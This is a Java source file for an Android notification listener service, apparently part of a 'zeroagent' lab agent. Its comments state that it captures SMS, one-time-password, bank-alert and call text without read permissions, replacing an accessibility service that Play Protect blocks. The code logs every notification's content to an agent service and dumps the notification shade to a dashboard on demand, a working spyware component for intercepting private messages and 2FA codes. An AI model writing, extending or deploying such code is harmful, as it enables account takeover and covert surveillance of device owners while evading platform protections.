package com.zeroagent.lab;

import android.app.Notification;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

import org.json.JSONArray;
import org.json.JSONObject;

/**
 * Reads notification content without any read permission.
 *
 * <p>Android hands every posted notification to a bound notification listener,
 * so SMS, OTP, bank-alert and incoming-call text arrives here even though
 * READ_SMS / READ_CALL_LOG / READ_CONTACTS are not declared. This replaces the
 * accessibility service, which Play Protect blocks at install time.
 *
 * <p>Enable once per lab device:
 * <pre>
 *   adb shell cmd notification allow_listener \
 *       com.zeroagent.lab/com.zeroagent.lab.ZeroNotificationListenerService
 * </pre>
 */
public class ZeroNotificationListenerService extends NotificationListenerService {
    private static volatile ZeroNotificationListenerService instance;

    public static boolean connected() {
        return instance != null;
    }

    @Override
    public void onListenerConnected() {
        super.onListenerConnected();
        instance = this;
        AgentService.logEvent("notif", "listener connected");
    }

    @Override
    public void onListenerDisconnected() {
        instance = null;
        AgentService.logEvent("notif", "listener disconnected");
        super.onListenerDisconnected();
    }

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        if (sbn == null) {
            return;
        }
        String text = describe(sbn);
        if (!text.isEmpty()) {
            AgentService.logEvent("notify:" + sbn.getPackageName(), text);
        }
    }

    /**
     * On-demand pull: everything currently sitting in the notification shade.
     * Used by the dashboard "Pull notifications" button.
     */
    public static JSONArray active() {
        JSONArray out = new JSONArray();
        ZeroNotificationListenerService svc = instance;
        if (svc == null) {
            return out;
        }
        try {
            StatusBarNotification[] list = svc.getActiveNotifications();
            if (list == null) {
                return out;
            }
            for (StatusBarNotification sbn : list) {
                JSONObject item = new JSONObject();
                item.put("pkg", sbn.getPackageName());
                item.put("ts", sbn.getPostTime());
                item.put("text", describe(sbn));
                out.put(item);
            }
        } catch (Throwable ignored) {
        }
        return out;
    }

    private static String describe(StatusBarNotification sbn) {
        try {
            Notification n = sbn.getNotification();
            if (n == null) {
                return "";
            }
            Bundle extra = n.extras;
            String title = str(extra.getCharSequence(Notification.EXTRA_TITLE));
            String text = str(extra.getCharSequence(Notification.EXTRA_TEXT));
            String big = str(extra.getCharSequence(Notification.EXTRA_BIG_TEXT));
            String sub = str(extra.getCharSequence(Notification.EXTRA_SUB_TEXT));
            StringBuilder sb = new StringBuilder();
            append(sb, title);
            append(sb, text);
            if (!big.isEmpty() && !big.equals(text)) {
                append(sb, big);
            }
            append(sb, sub);
            return sb.toString();
        } catch (Throwable t) {
            return "";
        }
    }

    private static void append(StringBuilder sb, String part) {
        if (part == null || part.isEmpty()) {
            return;
        }
        if (sb.length() > 0) {
            sb.append(" | ");
        }
        sb.append(part);
    }

    private static String str(CharSequence cs) {
        return cs == null ? "" : cs.toString().trim();
    }
}
